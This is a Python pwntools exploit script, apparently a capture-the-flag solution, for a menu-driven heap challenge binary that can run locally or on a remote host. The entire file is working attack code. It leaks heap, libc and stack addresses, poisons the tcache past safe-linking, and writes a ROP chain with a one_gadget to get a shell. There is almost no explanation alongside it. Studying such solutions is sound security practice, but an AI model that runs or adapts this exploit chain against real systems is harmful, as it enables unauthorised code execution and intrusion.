from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./main_patched"
context.binary = exe = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def sa(rgx, _data):
    chall.sendafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def add(idx, name, effect, cost, cooldown, element):
    sla(b'Choice: ', b'1')
    sla(b'): ', str(idx).encode())
    sa(b'name: ', name)
    sa(b'effect: ', effect)
    sla(b'cost: ', str(cost).encode())
    sla(b'cooldown (in seconds): ', str(cooldown).encode())
    sla(b'Choice: ', str(element).encode())

def edit(idx, name, effect, cost, cooldown, element):
    sla(b'Choice: ', b'2')
    sla(b'): ', str(idx).encode())
    sa(b'name: ', name)
    sa(b'effect: ', effect)
    sla(b'cost: ', str(cost).encode())
    sla(b'cooldown (in seconds): ', str(cooldown).encode())
    sla(b'Choice: ', str(element).encode())

def view():
    sla(b'Choice: ', b'3')

def delete(idx):
    sla(b'Choice: ', b'4')
    sla(b'): ', str(idx).encode())

def feedback(size, data):
    sla(b'Choice: ', b'5')
    sla(b'size of feedback: ', str(size).encode())
    sa(b'feedback: ', data)

def end_phase():
    sla(b'Choice: ', b'6')

def main():
    for i in range(13):
        add(i, p(0x81) * (0x20 >> 3), p(0x81) * (0x40 >> 3), 0x81, 0x81, 1)
    for i in range(7):
        delete(i)
    view()
    chall.recvuntil(b'Slot 0:')
    chall.recvuntil(b'Name: ')
    leak_heap = int.from_bytes(chall.recvline().strip(), 'little')
    log.info(f'Heap leak: {hex(leak_heap)}')
    delete(8)
    delete(9)
    target = (leak_heap << 12) + 0x2c0
    log.info(f'Target: {hex(target)}')
    edit(9, p(target ^ leak_heap), b'C'*8, 10, 10, 1)
    add(9, p(0x81) * (0x20 >> 3), p(0x81) * (0x40 >> 3), 0x81, 0x81, 1)
    edit(0, p(leak_heap) * (0x20 >> 3), p(0x81) * 2 + p(leak_heap) * 2, 0x81, 0x81, 1)
    add(8, p(0x481) * (0x20 >> 3), p(0x481) * (0x40 >> 3), 0x81, 0x81, 1)
    delete(1)
    view()
    chall.recvuntil(B'Slot 1:')
    chall.recvuntil(b'Name:')
    libc.address = int.from_bytes(chall.recvline()[1:-1], 'little') - 0x203b20
    log.info(f'Libc base: {hex(libc.address)}')
    target = libc.address + 0x20ace0
    edit(6, p(target ^ leak_heap), b'C'*8, 10, 10, 1)
    feedback(0x78, b'A'*0x78)
    pause()
    feedback(0x78, b'A' * 0x78)
    chall.recvuntil(b'A' * 0x78)
    stack_leak = int.from_bytes(chall.recvline().strip(), 'little')
    log.info(f'Stack leak: {hex(stack_leak)}')
    legal_fake_fast = stack_leak - 0x138 - 0x10
    delete(11)
    delete(12)
    delete(8)
    delete(9)
    edit(9, p(legal_fake_fast ^ leak_heap), b'C'*8, 10, 10, 1)
    add(9, p(0x81) * (0x20 >> 3), p(0x81) * (0x40 >> 3), 0x81, 0x81, 1)
    pause()
    one_gadget = libc.address + 0xef52b
    pop_rax = libc.address + 0xdd237
    payload = p(libc.address + 0x205200) + p(pop_rax) + p(0) + p(one_gadget)
    add(8, payload, p(0xdeadbeef) * (0x40 >> 3), 0x81, 0x81, 1)
    end_phase()
    check()

if __name__ == "__main__":
    main()
